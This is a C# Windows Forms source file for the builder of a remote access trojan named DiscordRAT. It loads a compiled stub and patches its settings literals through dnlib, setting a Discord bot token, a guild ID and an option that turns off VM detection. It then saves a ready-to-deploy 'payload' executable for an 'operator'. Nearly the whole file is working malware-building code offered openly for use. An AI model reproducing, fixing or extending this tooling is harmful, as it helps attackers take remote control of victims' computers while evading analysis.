using dnlib.DotNet;
using dnlib.DotNet.Emit;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace builder
{
    /// <summary>
    /// Builds a client payload: loads the compiled stub, rewrites the two settings literals and
    /// writes the patched EXE to the path the operator picks in the save dialog.
    /// </summary>
    internal partial class Form1 : Form
    {
        /// <summary>
        /// Stub names in lookup order. <c>DiscordRAT.exe</c> is what the project emits now;
        /// the other two are the old name and the GitHub-renamed release asset, kept so a
        /// release downloaded before the rename still builds.
        /// </summary>
        private static readonly string[] StubNames = { "DiscordRAT.exe", "Discord.rat.exe", "Discord rat.exe" };

        private const string OutputName = "DiscordRAT.exe";
        private const string SettingsType = "Discord_rat.settings";

        private static readonly Color Success = Color.FromArgb(63, 185, 80);
        private static readonly Color Error = Color.FromArgb(248, 81, 73);
        private static readonly Color Neutral = Color.FromArgb(224, 224, 224);

        private bool building;

        public Form1()
        {
            InitializeComponent();
        }

        /// <summary>Reveals or masks the token field.</summary>
        private void checkBox1_CheckedChanged(object sender, EventArgs e)
        {
            textBox1.UseSystemPasswordChar = !checkBox1.Checked;
        }

        /// <summary>Rejects everything that is not a digit; a guild id has no other character.</summary>
        private void textBox2_KeyPress(object sender, KeyPressEventArgs e)
        {
            if (!char.IsControl(e.KeyChar) && !char.IsDigit(e.KeyChar))
            {
                e.Handled = true;
            }
        }

        /// <summary>Writes the status line in the colour that matches the outcome.</summary>
        private void SetStatus(string text, Color color)
        {
            statusLabel.ForeColor = color;
            statusLabel.Text = text;
        }

        /// <summary>Validates both fields, patches the stub and writes the payload.</summary>
        private async void button1_Click(object sender, EventArgs e)
        {
            if (building)
            {
                return;
            }
            string token = textBox1.Text.Trim();
            string guild = textBox2.Text.Trim();
            if (token.Length < 20)
            {
                SetStatus("Bot token is missing or too short.", Error);
                return;
            }
            if (guild.Length < 18 || guild.Length > 20)
            {
                SetStatus("Guild ID must be 18-20 digits.", Error);
                return;
            }
            string stub = ResolveStub();
            if (stub == null)
            {
                SetStatus("Payload stub not found. Put " + StubNames[0] + " next to builder.exe.", Error);
                return;
            }

            string outPath;
            using (SaveFileDialog dialog = new SaveFileDialog())
            {
                dialog.Title = "Save payload";
                dialog.Filter = "Executable (*.exe)|*.exe";
                dialog.FileName = OutputName;
                dialog.DefaultExt = "exe";
                dialog.AddExtension = true;
                dialog.OverwritePrompt = true;
                // the operator picks the destination; cancel writes nothing at all
                if (dialog.ShowDialog(this) != DialogResult.OK)
                {
                    SetStatus("Build cancelled.", Neutral);
                    return;
                }
                outPath = dialog.FileName;
            }
            SetBuilding(true);
            SetStatus("Building...", Neutral);
            try
            {
                await Task.Run(delegate { Patch(stub, outPath, token, guild, chkBypassVm.Checked); });
                outputLabel.Text = outPath;
                SetStatus("Done. " + outPath, Success);
            }
            catch (Exception error)
            {
                SetStatus("Build failed: " + error.Message, Error);
            }
            finally
            {
                SetBuilding(false);
            }
        }

        /// <summary>Locks the form while the patch runs on a worker thread.</summary>
        private void SetBuilding(bool active)
        {
            building = active;
            button1.Enabled = !active;
            button1.Text = active ? "Building" : "Build";
            textBox1.ReadOnly = active;
            textBox2.ReadOnly = active;
            checkBox1.Enabled = !active;
            chkBypassVm.Enabled = !active;
        }

        /// <summary>
        /// Finds the compiled stub. The upstream builder only looked at
        /// <c>CurrentDirectory\Release</c>, which misses a normal Release build.
        /// </summary>
        private static string ResolveStub()
        {
            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string[] folders =
            {
                baseDir,
                Path.Combine(baseDir, "Release"),
                Environment.CurrentDirectory,
                Path.Combine(Environment.CurrentDirectory, "Release"),
                Path.GetFullPath(Path.Combine(baseDir, @"..\..\..\..\Discord rat\bin\Release"))
            };
            foreach (string folder in folders)
            {
                foreach (string name in StubNames)
                {
                    string candidate = Path.Combine(folder, name);
                    if (File.Exists(candidate))
                    {
                        return candidate;
                    }
                }
            }
            return null;
        }

        /// <summary>
        /// Rewrites the three <c>ldstr</c> operands in <c>settings</c>. Setting them by index
        /// breaks if the compiler ever reorders the field initialisers, so the literals are
        /// located by opcode instead. The third literal is <c>AllowVm</c>: "1" when the
        /// operator ticked "Allow VM", empty otherwise.
        /// </summary>
        private static void Patch(string stub, string outPath, string token, string guild, bool allowVm)
        {
            AssemblyDef assembly = AssemblyDef.Load(stub);
            TypeDef settings = FindSettingsType(assembly);
            if (settings == null)
            {
                throw new InvalidOperationException("Stub has no " + SettingsType + " type.");
            }
            MethodDef initializer = settings.FindMethod(".cctor");
            if (initializer == null || initializer.Body == null)
            {
                throw new InvalidOperationException("Stub settings type has no static constructor.");
            }
            List<Instruction> literals = new List<Instruction>();
            foreach (Instruction instruction in initializer.Body.Instructions)
            {
                if (instruction.OpCode == OpCodes.Ldstr)
                {
                    literals.Add(instruction);
                }
            }
            if (literals.Count < 3)
            {
                throw new InvalidOperationException("Stub settings type does not hold three string literals.");
            }
            literals[0].Operand = token;
            literals[1].Operand = guild;
            literals[2].Operand = allowVm ? "1" : string.Empty;
            assembly.Write(outPath);
        }

        /// <summary>The single module that carries the settings type.</summary>
        private static TypeDef FindSettingsType(AssemblyDef assembly)
        {
            foreach (ModuleDef module in assembly.Modules)
            {
                foreach (TypeDef type in module.GetTypes())
                {
                    if (type.FullName == SettingsType)
                    {
                        return type;
                    }
                }
            }
            return null;
        }
    }
}
